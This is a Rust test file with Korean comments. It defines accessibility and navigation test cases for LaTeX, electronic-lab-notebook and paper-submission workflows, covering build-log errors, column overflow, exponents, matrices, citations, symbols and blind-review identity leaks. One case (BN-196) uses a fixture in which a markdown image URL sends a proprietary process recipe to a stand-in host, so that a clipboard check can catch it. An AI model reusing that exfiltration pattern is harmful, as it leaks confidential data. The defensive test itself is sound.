//! Wave Y · 전자연구노트(ELN) · 수식/논문 조판 LaTeX 데스크탑 · 웹 IDE (BN-193 ~ BN-200).
//!
//! 판정은 premium-discount 엔진과 louis-vision 엔진 크레이트가 한다: nav(빌드 로그의 멈춘 오류 · 틀을 넘친 상자 · 익명 심사본 신원 ·
//! 클립보드 검사 · 알림 묶기 · 번호 · 실시간 마찰 · 귀책), relay(과학 표기 · 평탄해진 지수 · 신구 대체), nms(수식 괄호 짝 · 행렬 칸),
//! lv-doc(범례 몇 장으로 만든 기호 사전). SyncTeX 역점프 · 점자 수식 표기(Nemeth) · 반출 등급 판정(louis-vision 결함 L5)은 호스트 몫이다.

use std::collections::HashMap;

use lv_doc::vision::symbols::{SymbolDict, SymbolFeature};
use premium_discount_nav::{
    check_clipboard, first_error, group_repeats, identity_leaks, overflowing, BehaviorParams, CoalesceOutcome, Episode, FrameContext, MarkOutcome, MarkType, Numbered, Rect,
    Role, Signal, SpeechCoalescer, StickyConfig, StickyNumberer, MERGE_IOU, SPEECH_COALESCE_WINDOW_MS,
};
use premium_discount_nms::embed::HashedNgramEmbedder;
use premium_discount_nms::mathsrc::{bracket_mismatch, matrix_cells};
use premium_discount_relay::{flattened_exponent, scientific_value, supersessions, Entry, Record, RelayConfig, Sentence, Token};

use super::course::{app_hash, commit, pacemaker_course, press, screen, step_ref, timeline};
use super::kit::{ev, finish, friction_trace, marks_against, nav_cold_start, only_bottleneck, pacemaker_baselines, quota_d_survival, reduce, region, step_index, ACCESSIBLE};
use super::rng::SplitMix64;
use super::suite::{CaseOutcome, Ctx, Runner};
use super::trace::TraceSink;

pub const RUNNERS: &[(&str, Runner)] = &[
    ("BN-193", bn_193),
    ("BN-194", bn_194),
    ("BN-195", bn_195),
    ("BN-196", bn_196),
    ("BN-197", bn_197),
    ("BN-198", bn_198),
    ("BN-199", bn_199),
    ("BN-200", bn_200),
];

const W: &str = "W30";

fn cx(screen_key: &str, now_ms: i64) -> FrameContext {
    FrameContext { screen_key: Some(screen_key.into()), now_ms, ..FrameContext::default() }
}

fn number_of(v: &[Numbered], anchor: &str) -> Option<u8> {
    v.iter().find(|n| n.region.anchor == anchor).and_then(|n| n.number)
}

fn peek_episode(away: &str, dwell_ms: i64) -> Episode {
    Episode {
        events: vec![
            ev(0, Signal::Picked, "#main"),
            ev(900, Signal::Hovered, away),
            ev(900 + dwell_ms, Signal::Backtracked, away),
            ev(1_800 + dwell_ms, Signal::Engaged, "#main"),
        ],
    }
}

// ---------------------------------------------------------------------------------------------------------------- BN-193

pub fn bn_193(ctx: &Ctx) -> CaseOutcome {
    let mut out = CaseOutcome::new(ctx.id());
    let mut rng = ctx.rng();
    let mut sink = TraceSink::default();
    let p1 = ctx.persona("P1");
    // L2: 800 log lines (package info, file opens, overfull warnings), and the one line that stopped the build
    let source_342 = r"In Figure~\ref{fig:flow} the \textcolr{red}{critical path} grows linearly.";
    let mut log: Vec<String> = Vec::new();
    for i in 0..380 {
        log.push(format!("Package xcolor Info: Model `cmy' substituted by `cmy0' on input line {i}."));
        if i % 19 == 0 {
            log.push(format!("Overfull \\hbox ({}.{}pt too wide) in paragraph at lines {}--{}", 3 + i % 7, i % 10, 100 + i, 104 + i));
        }
    }
    log.push("LaTeX Warning: Reference `fig:3' on page 2 undefined on input line 210.".into());
    log.push("! Undefined control sequence.".into());
    log.push(r"l.342 In Figure~\ref{fig:flow} the \textcolr".into());
    log.push("                                              {red}{critical path} grows linearly.".into());
    while log.len() < 800 {
        log.push(format!("(./chapters/sec{}.tex)", log.len()));
    }
    let lines: Vec<&str> = log.iter().map(String::as_str).collect();
    let hit = first_error(&lines);
    // the caret goes to the end of the macro the engine names: its column in the source line
    let truth_col = source_342.find(r"\textcolr").map(|i| (i + r"\textcolr".len() + 1) as u32);
    let info: Vec<(i64, &str)> = lines.iter().enumerate().filter(|(_, l)| l.starts_with("Package xcolor Info")).map(|(i, l)| (i as i64 * 3, *l)).collect();
    let groups = group_repeats(&info, 1_000);
    out.metric("log_lines", lines.len() as f64);
    out.metric("info_groups", groups.len() as f64);
    out.check(
        "the_stopping_error_named_with_line_and_column",
        lines.len() == 800 && hit.as_ref().is_some_and(|h| h.line == Some(342) && h.column == truth_col && h.message.starts_with("Undefined control sequence")) && groups.len() == 1,
        format!("{hit:?} (truth column {truth_col:?}); {} info lines in {} group", info.len(), groups.len()),
    );
    // PM-P5: the compile step is the single bottleneck of the fix course
    let path = [screen("편집기"), press("Ctrl+Enter 컴파일"), press("오류 줄로 이동"), commit("PDF 다시 빌드")];
    let sighted_ms = [5_000, 3_000, 4_000];
    let ghost = pacemaker_course(W, &path, &sighted_ms, 50, 0.10, ACCESSIBLE, &mut rng);
    let steps: Vec<i64> = sighted_ms.iter().map(|ms| p1.paced_ms(*ms as f64)).collect();
    let run = reduce(W, &timeline(&path, &steps, 0), &ghost.steps, &[]);
    let d = step_index(W, &run, &path[1]);
    let (only_d, mask, cruise) = only_bottleneck(&mut sink, W, &run, d, &[Signal::Retried, Signal::Backtracked], &[]);
    out.check("pm_p5_only_the_compile_at_fault", only_d && cruise == 0, format!("step {d}, mask {mask:#06b}"));
    out.host("정보 로그는 건너뛰고 '342행 \\textcolr: 정의되지 않은 명령' 한 줄 브리핑, 배지 하나로 에디터 342행 해당 칸에 캐럿", "raon-zena · louis-vision lv-screen");
    finish(out, sink)
}

// ---------------------------------------------------------------------------------------------------------------- BN-194

pub fn bn_194(ctx: &Ctx) -> CaseOutcome {
    let mut out = CaseOutcome::new(ctx.id());
    let mut sink = TraceSink::default();
    // L1 · L2: page 3 of a two-column paper (A4, 210 mm); the vision pass gives each line's box. Line 14 of the right column is an
    // equation that runs 18 mm past the column
    let cols = [Rect::new(0.10, 0.08, 0.37, 0.84).expect("col"), Rect::new(0.53, 0.08, 0.35, 0.84).expect("col")];
    let mut lines: Vec<Rect> = Vec::new();
    for c in 0..2 {
        for k in 0..30 {
            let (x, w) = (cols[c].x, cols[c].w - 0.005 * ((k % 5) as f32));
            let w = if c == 1 && k == 13 { cols[c].w + 18.0 / 210.0 } else { w };
            lines.push(Rect::new(x, 0.09 + k as f32 * 0.027, w, 0.02).expect("line"));
        }
    }
    let over = overflowing(&lines, &cols, 1.0 / 210.0);
    let found: Vec<(usize, f32)> = over.iter().map(|(i, o)| (*i, o * 210.0)).collect();
    // L4: split into two lines inside the column: nothing spills
    let mut fixed = lines.clone();
    fixed[30 + 13] = Rect::new(cols[1].x, fixed[43].y, cols[1].w - 0.01, 0.02).expect("line");
    let after = overflowing(&fixed, &cols, 1.0 / 210.0);
    out.metric("overflow_mm", found.first().map_or(0.0, |f| f64::from(f.1)));
    out.check(
        "spill_past_the_column_found_and_cleared",
        found.len() == 1 && found[0].0 == 43 && (found[0].1 - 18.0).abs() < 0.2 && after.is_empty(),
        format!("found {found:?} (line 14 of the right column = box 43), after split {after:?}"),
    );
    // PM-P2: a look at the PDF and back to the source is a peek
    let p = BehaviorParams::default();
    let cc = app_hash("W30-texstudio");
    let mut b = pacemaker_baselines(&cc);
    let episode = peek_episode("#pdf-preview", 7_000);
    let d = b.decide(&cc, "0xtex-source", None, &episode, &p);
    out.check("pm_p2_pdf_peek_not_marked_down", d.screen.mark != Some(MarkType::Discount), format!("{:?} z {:?}", d.screen.mark, d.screen.z));
    sink.nav_friction(&mut b, &cc, "0xtex-source-2", &episode, 9_000, &p, "");
    out.host("'3페이지 오른쪽 단 14번째 줄 수식이 단 경계를 18 mm 넘음' 고지와 SyncTeX 역매핑으로 \\begin{equation} 블록 이동", "raon-zena · louis-vision lv-doc");
    finish(out, sink)
}

// ---------------------------------------------------------------------------------------------------------------- BN-195

pub fn bn_195(ctx: &Ctx) -> CaseOutcome {
    let mut out = CaseOutcome::new(ctx.id());
    let mut rng = ctx.rng();
    let mut sink = TraceSink::default();
    let (p1, p3) = (ctx.persona("P1"), ctx.persona("P3"));
    // L2 · L3: the ELN rows as the text extractor gives them (superscripts flattened) and as tagged; limit <= 1.0 x 10^3 CFU/g
    let rows = [
        ("기준", "≤ 1.0 × 10^3 CFU/g", "≤ 1.0 × 103 CFU/g", 1.0e3),
        ("시료 A", "2.0 × 10^2 CFU/g", "2.0 × 102 CFU/g", 2.0e2),
        ("시료 B", "1.0 × 10⁴ CFU/g", "1.0 × 104 CFU/g", 1.0e4),
        ("시료 C", "9.5 × 10^2 CFU/g", "9.5 × 102 CFU/g", 9.5e2),
    ];
    let limit = scientific_value(rows[0].1).unwrap_or(f64::NAN);
    let (mut right, mut flagged, mut naive_flips) = (0usize, 0usize, 0usize);
    for (_, tagged, flat, truth) in &rows[1..] {
        let pass_truth = *truth <= 1.0e3;
        let tagged_v = scientific_value(tagged).unwrap_or(f64::NAN);
        let flat_v = scientific_value(flat).unwrap_or(f64::NAN);
        right += usize::from((tagged_v <= limit) == pass_truth && (flat_v <= scientific_value(rows[0].2).unwrap_or(f64::NAN)) == pass_truth);
        flagged += usize::from(flattened_exponent(flat));
        // the naive reading: "2.0 × 102" as 2.0 x 102 = 204 against "1.0 × 103" as 103
        let naive = |s: &str| {
            let nums: Vec<f64> = s.split(|c: char| !c.is_ascii_digit() && c != '.').filter_map(|t| t.parse().ok()).collect();
            nums.iter().product::<f64>()
        };
        naive_flips += usize::from((naive(flat) <= naive(rows[0].2)) != pass_truth);
    }
    out.metric("judgements_right", right as f64 / 3.0);
    out.metric("naive_flips", naive_flips as f64);
    out.check(
        "exponents_kept_and_the_counterexample_rejected",
        right == 3 && flagged == 3 && flattened_exponent(rows[0].2) && naive_flips >= 1 && limit == 1.0e3,
        format!("right {right}/3, flattened flagged {flagged}/3, the naive reading flips {naive_flips}"),
    );
    // L4: P3 asks in pieces; one utterance
    let mut coal = SpeechCoalescer::new();
    let mut said = Vec::new();
    for (t, piece) in [(1_000u64, "시료 비..."), (2_100, "기준"), (3_200, "넘어?")] {
        if let CoalesceOutcome::Ready(s) | CoalesceOutcome::CancelledAndReplaced(s) = coal.push(piece, t) {
            said.push(s);
        }
    }
    said.extend(coal.flush_if_due(3_200 + SPEECH_COALESCE_WINDOW_MS));
    out.check("split_question_one_utterance", said.len() == 1, format!("{said:?}"));
    // PM-P3: the course keeps the committed e-signature, for P1 and P3
    let path = [screen("실험 노트"), press("결과 표"), press("기준 대조"), commit("전자서명")];
    let sighted_ms = [2_000, 3_000, 2_500];
    let ghost = pacemaker_course(W, &path, &sighted_ms, 50, 0.10, ACCESSIBLE, &mut rng);
    for who in [&p1, &p3] {
        let steps: Vec<i64> = sighted_ms.iter().map(|ms| who.paced_ms(*ms as f64)).collect();
        let run = reduce(W, &timeline(&path, &steps, 0), &ghost.steps, &[]);
        let keep = step_ref(W, &path[3]).hash;
        out.check(&format!("pm_p3_{}_committed_signature_kept", who.id.to_lowercase()), run.steps.iter().any(|s| s.hash == keep), format!("{} steps", run.steps.len()));
        friction_trace(&mut sink, W, &run, &[], "");
    }
    out.host("평탄해진 지수가 보이면 원문 서식(<sup>)을 다시 읽고 '10의 3승' 으로 답한다, 시료 B 는 G2RejectContradictionLock", "raon-zena · louis-vision lv-doc · lv-agent");
    finish(out, sink)
}

// ---------------------------------------------------------------------------------------------------------------- BN-196

pub fn bn_196(ctx: &Ctx) -> CaseOutcome {
    let mut out = CaseOutcome::new(ctx.id());
    let mut sink = TraceSink::default();
    // L3: the export dialog's copy handler appends a markdown image whose address carries the process recipe; the clipboard differs
    // from the selected abstract and is held before it is pasted anywhere
    let selected = "Abstract: a cathode coating that keeps capacity above 92 % after 1,000 cycles.";
    let exfil = format!("{selected}\n![x](https://cdn.conference-upload.example/p.png?d=Ni0.88Co0.09Al0.03-sinter-780C)");
    let check = check_clipboard(selected, &exfil);
    out.check("markdown_image_exfil_held_at_the_clipboard", check.suspicious() && check.differs, format!("{check:?}"));
    // the export form keeps the security-review form reachable by number
    let form = vec![
        region("export>open-portal", Role::Button, "학회 포털로 내보내기", (0.60, 0.80, 0.18, 0.05)),
        region("export>review", Role::Button, "보안심사 요청", (0.40, 0.80, 0.18, 0.05)),
        region("export>cancel", Role::Button, "취소", (0.20, 0.80, 0.12, 0.05)),
    ];
    let (numbered, _) = StickyNumberer::new(StickyConfig::default()).update(form, &HashMap::new(), MERGE_IOU, &cx("W30-export", 0));
    out.check("security_review_numbered", number_of(&numbered, "export>review").is_some(), format!("{:?}", number_of(&numbered, "export>review")));
    out.check("pm_p8_min_obs_abstain", nav_cold_start(&mut sink, "W30-eln-export"), "nav cold start");
    out.host("louis-vision 결함 L5: Classified → Open 직반출을 막는 판정 함수가 없다 (IpPatentSecCheckInput 만 있고 판정은 앱에도 없음, WriterGuard 는 docs-io 기능)", "louis-vision lv-domain sec_eng_mro_hr.rs · lv-doc writer (재고정 회차)");
    out.host("미승인 국가핵심기술 반출 0 B 와 G3ViolationHighRisk 보안심사 양식(팀장 + 보안책임자 공동서명) 안내", "louis-vision apps/louis · lv-agent");
    finish(out, sink)
}

// ---------------------------------------------------------------------------------------------------------------- BN-197

pub fn bn_197(ctx: &Ctx) -> CaseOutcome {
    let mut out = CaseOutcome::new(ctx.id());
    let mut rng = ctx.rng();
    let mut sink = TraceSink::default();
    let p7 = ctx.persona("P7");
    // L1 · L3: a 4 x 4 Jacobian of nested fractions; every cell has a byte span in the source
    let cell = |i: usize, j: usize| format!(r"\frac{{\partial f_{i}}}{{\partial x_{j}}}");
    let body: Vec<String> = (1..=4).map(|i| (1..=4).map(|j| cell(i, j)).collect::<Vec<_>>().join(" & ")).collect();
    let src = format!(r"J = \begin{{pmatrix}} {} \end{{pmatrix}}", body.join(r" \\ "));
    let cells = matrix_cells(&src);
    let shape_ok = cells.as_ref().is_some_and(|c| c.len() == 4 && c.iter().all(|r| r.len() == 4));
    let target = cells.as_ref().and_then(|c| c.get(2).and_then(|r| r.get(1)).copied());
    let target_text = target.map(|(s, e)| src[s..e].to_string());
    out.check(
        "matrix_addressed_by_row_and_column",
        shape_ok && target_text.as_deref() == Some(cell(3, 2).as_str()) && bracket_mismatch(&src).is_none(),
        format!("shape ok {shape_ok}, (3, 2) = {target_text:?}"),
    );
    // L2: a closing brace lost in row 3: the first unmatched place lies inside that row
    let broken = src.replacen(&cell(3, 2), &cell(3, 2).replacen('}', "", 1), 1);
    let at = bracket_mismatch(&broken);
    let row3 = cells.as_ref().and_then(|c| c.get(2)).map(|r| (r[0].0, r[3].1));
    out.check("lost_brace_found_in_its_row", at.is_some_and(|a| row3.is_some_and(|(s, e)| (s..e + 8).contains(&a))), format!("mismatch at {at:?}, row 3 spans {row3:?}"));
    // the 40-cell braille line for the routed cell stays inside the display
    let braille = "(3,2) ∂f3/∂x2".to_string();
    out.check("braille_line_fits_the_display", braille.chars().count() <= p7.braille_cells.unwrap_or(40) as usize, braille);
    // PM-P1: 50 sighted clicks into the rendered math and 3 routing-key detours: the detour survives
    let sighted = [screen("수식 편집"), press("렌더된 수식 클릭"), commit("기호 수정")];
    let ghost = pacemaker_course(W, &sighted, &[2_500, 3_000], 50, 0.10, 0, &mut rng);
    let detour_path = [screen("수식 편집"), press("행렬 구조 읽기"), press("라우팅 키 (3, 2)"), commit("기호 수정")];
    let detour = pacemaker_course(W, &detour_path, &[3_000, 2_000, 3_000], 3, 0.05, ACCESSIBLE, &mut rng);
    let survival = quota_d_survival(&ghost, &[&detour]);
    let run = reduce(W, &timeline(&detour_path, &[3_000.0, 2_000.0, 3_000.0].map(|ms| p7.paced_ms(ms)), 0), &detour.steps, &[]);
    let marks = marks_against(&run, &detour, p7.rho_u, 0);
    out.check("pm_p1_routing_detour_survives", survival == 1.0 && marks.as_ref().is_some_and(|m| !m.contains(&MarkOutcome::Discount)), format!("survival {survival}, marks {marks:?}"));
    friction_trace(&mut sink, W, &run, &[], "");
    out.host("Nemeth 점자 수식과 음성 요약을 [행 × 열] · [분자 / 분모] 계층으로 1:1 동기 출력, 라우팅 키로 칸 시작에 캐럿", "raon-zena · louis-vision lv-doc");
    finish(out, sink)
}

// ---------------------------------------------------------------------------------------------------------------- BN-198

fn tok(text: &str, lemma: &str, upos: &str, deprel: &str, head: usize) -> Token {
    Token { text: text.into(), lemma: lemma.into(), upos: upos.into(), deprel: deprel.into(), head }
}

/// "<모델> reduces error by <값> %" 를 손으로 분석한 문장
fn finding(model: &str, value: &str) -> Sentence {
    Sentence {
        text: format!("{model} reduces error by {value} %"),
        tokens: vec![
            tok(model, model, "PROPN", "nsubj", 2),
            tok("reduces", "reduce", "VERB", "root", 0),
            tok("error", "error", "NOUN", "obj", 2),
            tok("by", "by", "ADP", "case", 5),
            tok(value, value, "NUM", "obl", 2),
            tok("%", "%", "SYM", "nmod", 5),
        ],
    }
}

pub fn bn_198(ctx: &Ctx) -> CaseOutcome {
    let mut out = CaseOutcome::new(ctx.id());
    let mut sink = TraceSink::default();
    // L2: the same title as a 2024 preprint (12 %) and the 2025 journal version (9 %); a namesake author's other paper on another title
    let preprint = Record { sentences: vec![finding("FlowNet", "12")], at_ms: 1_704_067_200_000 };
    let journal = Record { sentences: vec![finding("FlowNet", "9")], at_ms: 1_735_689_600_000 };
    let namesake = Record { sentences: vec![finding("GraphFlow", "4")], at_ms: 1_720_000_000_000 };
    let entries = [
        Entry { id: "kim2024-preprint", cc: "cite:flownet", to: Some("flownet-paper"), record: &preprint },
        Entry { id: "kim2025-journal", cc: "cite:flownet", to: Some("flownet-paper"), record: &journal },
        Entry { id: "kim2024-graphflow", cc: "cite:graphflow", to: Some("graphflow-paper"), record: &namesake },
    ];
    let e = HashedNgramEmbedder::default();
    let sup = supersessions(&entries, &e, &RelayConfig::default());
    let pairs: Vec<(&str, &str)> = sup.iter().map(|s| (s.old_id.as_str(), s.new_id.as_str())).collect();
    out.metric("supersessions", pairs.len() as f64);
    out.check(
        "preprint_superseded_by_the_journal_namesake_untouched",
        pairs == [("kim2024-preprint", "kim2025-journal")],
        format!("{pairs:?}"),
    );
    // L4 · L5: the citation popup's slots: the journal version first, the superseded preprint after it, the namesake its own slot
    let slots = vec![
        region("cite>kim2025-journal", Role::Menu, "Kim 2025 FlowNet (J. Comput. Phys.)", (0.30, 0.30, 0.40, 0.04)),
        region("cite>kim2024-preprint", Role::Menu, "Kim 2024 FlowNet (arXiv, 대체됨)", (0.30, 0.35, 0.40, 0.04)),
        region("cite>kim2024-graphflow", Role::Menu, "Kim 2024 GraphFlow", (0.30, 0.40, 0.40, 0.04)),
    ];
    let (numbered, _) = StickyNumberer::new(StickyConfig::default()).update(slots, &HashMap::new(), MERGE_IOU, &cx("W30-cite-popup", 0));
    out.check(
        "journal_version_slot_first",
        number_of(&numbered, "cite>kim2025-journal") == Some(1),
        format!("journal #{:?}, preprint #{:?}", number_of(&numbered, "cite>kim2025-journal"), number_of(&numbered, "cite>kim2024-preprint")),
    );
    out.check("pm_p8_min_obs_abstain", nav_cold_start(&mut sink, "W30-zotero"), "nav cold start");
    out.host("철회(Retracted) 표시는 서지 DB 의 메타데이터로 받아 epistemic_plane 출처 배지로 경고, 인용 팝업이 닫히면 본문 캐럿 복귀", "raon-zena · louis-vision");
    finish(out, sink)
}

// ---------------------------------------------------------------------------------------------------------------- BN-199

fn unit(v: Vec<f32>) -> Vec<f32> {
    let n = v.iter().map(|x| x * x).sum::<f32>().sqrt().max(1e-9);
    v.into_iter().map(|x| x / n).collect()
}

fn gaussian(rng: &mut SplitMix64) -> f32 {
    let (u1, u2) = (rng.unit().max(1e-12), rng.unit());
    ((-2.0 * u1.ln()).sqrt() * (2.0 * std::f64::consts::PI * u2).cos()) as f32
}

pub fn bn_199(ctx: &Ctx) -> CaseOutcome {
    let mut out = CaseOutcome::new(ctx.id());
    let mut rng = ctx.rng();
    let mut sink = TraceSink::default();
    // L3: six new symbols from a legend sheet, three samples each (64-dim image features); no model is called
    let classes = ["cryo_valve", "immersion_tank", "check_valve", "heat_exchanger", "flow_meter", "vent_stack"];
    let dim = 64usize;
    let protos: Vec<Vec<f32>> = (0..classes.len()).map(|_| unit((0..dim).map(|_| gaussian(&mut rng)).collect())).collect();
    let noisy = |p: &[f32], sigma: f32, rng: &mut SplitMix64| unit(p.iter().map(|x| x + sigma * gaussian(rng)).collect());
    let samples: Vec<(usize, Vec<f32>)> = (0..classes.len()).flat_map(|c| (0..3).map(move |k| (c, k))).map(|(c, _)| (c, noisy(&protos[c], 0.03, &mut rng))).collect();
    let dict = match SymbolDict::from_legend_samples(SymbolFeature::Pooled, classes.iter().map(|s| s.to_string()).collect(), &samples) {
        Ok(d) => d,
        Err(e) => {
            out.check("legend_dictionary_built", false, format!("{e}"));
            return finish(out, sink);
        }
    };
    // L4: 40 drawn instances a class, and 200 non-symbol fragments (pipe crossings blend two symbols, table corners are unrelated)
    let (mut hit, mut total) = (0usize, 0usize);
    for (c, p) in protos.iter().enumerate() {
        for _ in 0..40 {
            let m = dict.classify_with(&noisy(p, 0.03, &mut rng), 0.80, 0.05);
            hit += usize::from(m.class.as_deref() == Some(classes[c]));
            total += 1;
        }
    }
    let mut accepted = 0usize;
    for k in 0..200 {
        let frag = if k % 2 == 0 {
            // two different symbols blended (a pipe crossing between them)
            let a = k % classes.len();
            let b = (a + 1 + (k / 2) % (classes.len() - 1)) % classes.len();
            unit(protos[a].iter().zip(&protos[b]).map(|(x, y)| x + y).collect())
        } else {
            unit((0..dim).map(|_| gaussian(&mut rng)).collect())
        };
        accepted += usize::from(dict.classify_with(&frag, 0.80, 0.05).class.is_some());
    }
    let recall = hit as f64 / total as f64;
    let false_accept = accepted as f64 / 200.0;
    out.metric("symbol_recall", recall);
    out.metric("none_class_false_accept", false_accept);
    out.metric("model_calls", 0.0);
    out.check("legend_few_shot_recall_and_rejection", recall >= 0.95 && false_accept <= 0.01, format!("recall {recall:.3}, fragments accepted {accepted}/200"));
    out.check("pm_p8_min_obs_abstain", nav_cold_start(&mut sink, "W30-patent-scan"), "nav cold start");
    out.host("범례 시트의 기호 칸을 SigLIP2 로 뽑아 사전에 넣고, 공정 흐름을 음성으로 브리핑", "louis-vision lv-doc vision/symbols.rs (D12-S2) · raon-zena");
    finish(out, sink)
}

// ---------------------------------------------------------------------------------------------------------------- BN-200

pub fn bn_200(ctx: &Ctx) -> CaseOutcome {
    let mut out = CaseOutcome::new(ctx.id());
    let mut rng = ctx.rng();
    let mut sink = TraceSink::default();
    let p1 = ctx.persona("P1");
    // L2 · L3: the body is anonymous, the rest is not
    let identity = ["Jiwoo Kim", "Hanbit University", "hanbit.ac.kr"];
    let fields = [
        ("pdf:Author", "Jiwoo  Kim".to_string()),
        ("pdf:Creator", "LaTeX with hyperref".to_string()),
        ("figure-2:alt", "Test rig in the Hanbit University wind tunnel".to_string()),
        ("tex-comment", "% ask jiwoo.kim@hanbit.ac.kr about Table 3".to_string()),
        ("body", "We thank the anonymous reviewers for their comments.".to_string()),
        ("references", "[12] A. Author et al., Flow models, 2023.".to_string()),
    ];
    let view: Vec<(&str, &str)> = fields.iter().map(|(f, t)| (*f, t.as_str())).collect();
    let leaks = identity_leaks(&view, &identity);
    let mut where_: Vec<&str> = leaks.iter().map(|l| l.field.as_str()).collect();
    where_.dedup();
    // L4: rebuilt without metadata, alt-text identity or comments
    let cleaned: Vec<(&str, &str)> = view.iter().filter(|(f, _)| !where_.contains(f)).copied().collect();
    let after = identity_leaks(&cleaned, &identity);
    out.metric("identity_leaks_found", where_.len() as f64);
    out.metric("identity_bytes_after", after.iter().map(|l| l.end - l.start).sum::<usize>() as f64);
    out.check(
        "hidden_identity_found_and_none_left",
        where_ == ["pdf:Author", "figure-2:alt", "tex-comment"] && after.is_empty(),
        format!("found {where_:?}, after {after:?}"),
    );
    // PM-P3: the course keeps the committed submission
    let path = [screen("투고 검증"), press("메타데이터 감사"), press("살균 재조립"), commit("심사본 제출")];
    let sighted_ms = [2_000, 4_000, 3_000];
    let ghost = pacemaker_course(W, &path, &sighted_ms, 50, 0.10, ACCESSIBLE, &mut rng);
    let steps: Vec<i64> = sighted_ms.iter().map(|ms| p1.paced_ms(*ms as f64)).collect();
    let run = reduce(W, &timeline(&path, &steps, 0), &ghost.steps, &[]);
    let keep = step_ref(W, &path[3]).hash;
    out.check("pm_p3_committed_submission_kept", run.steps.iter().any(|s| s.hash == keep), format!("{} steps", run.steps.len()));
    friction_trace(&mut sink, W, &run, &[], "");
    out.host("PDF 속성 · 그림 대체 글 · 숨은 주석을 비우고 다시 묶은 뒤 '익명성 위반 위험 0' 을 알린다", "louis-vision lv-doc (sanitize_doc_ir, docs-io) · raon-zena");
    finish(out, sink)
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::blind_world::suite::{contract, Ctx};

    fn run(id: &str) -> CaseOutcome {
        let c = contract();
        let case = c["cases"].as_array().unwrap().iter().find(|x| x["id"] == id).unwrap().clone();
        let params = c["params"].clone();
        let (_, f) = RUNNERS.iter().find(|(r, _)| *r == id).unwrap();
        let out = f(&Ctx { case: &case, params: &params, seed: params["diag_world_seed"].as_u64().unwrap() });
        assert!(out.passed(), "{id}: {:#?}\n{:#?}", out.failures(), out.metrics);
        out
    }

    #[test]
    fn bn193_stopping_error_under_800_lines() {
        assert_eq!(run("BN-193").metrics["info_groups"], 1.0);
    }

    #[test]
    fn bn194_column_spill_found() {
        assert!((run("BN-194").metrics["overflow_mm"] - 18.0).abs() < 0.2);
    }

    #[test]
    fn bn195_exponents_kept() {
        assert_eq!(run("BN-195").metrics["judgements_right"], 1.0);
    }

    #[test]
    fn bn196_exfil_held_and_review_reachable() {
        run("BN-196");
    }

    #[test]
    fn bn197_matrix_cells_and_lost_brace() {
        run("BN-197");
    }

    #[test]
    fn bn198_preprint_superseded() {
        assert_eq!(run("BN-198").metrics["supersessions"], 1.0);
    }

    #[test]
    fn bn199_legend_few_shot() {
        assert!(run("BN-199").metrics["symbol_recall"] >= 0.95);
    }

    #[test]
    fn bn200_blind_review_identity() {
        assert_eq!(run("BN-200").metrics["identity_bytes_after"], 0.0);
    }

    #[test]
    fn every_wave_y_case_of_the_contract_has_a_runner_and_the_suite_writes_three_jsonl() {
        let c = contract();
        let ids: Vec<&str> = c["cases"].as_array().unwrap().iter().filter_map(|x| x["id"].as_str()).filter(|i| ("BN-193".."BN-201").contains(i)).collect();
        assert_eq!(ids.len(), 8);
        assert!(ids.iter().all(|i| RUNNERS.iter().any(|(r, _)| r == i)));
        let dir = std::env::temp_dir().join("pd-blind-nav-wave-y");
        let rep = crate::blind_world::suite::run_cases("diag", RUNNERS, Some(&dir), "blind_nav_wave_y").unwrap();
        assert!(rep.passed, "{:#?}", rep.cases.iter().flat_map(|c| c.failures()).collect::<Vec<_>>());
        for f in ["plan", "results", "sds_trace"] {
            let text = std::fs::read_to_string(dir.join(format!("blind_nav_wave_y_{f}.jsonl"))).unwrap();
            assert!(text.lines().count() >= 8, "{f}");
        }
    }
}
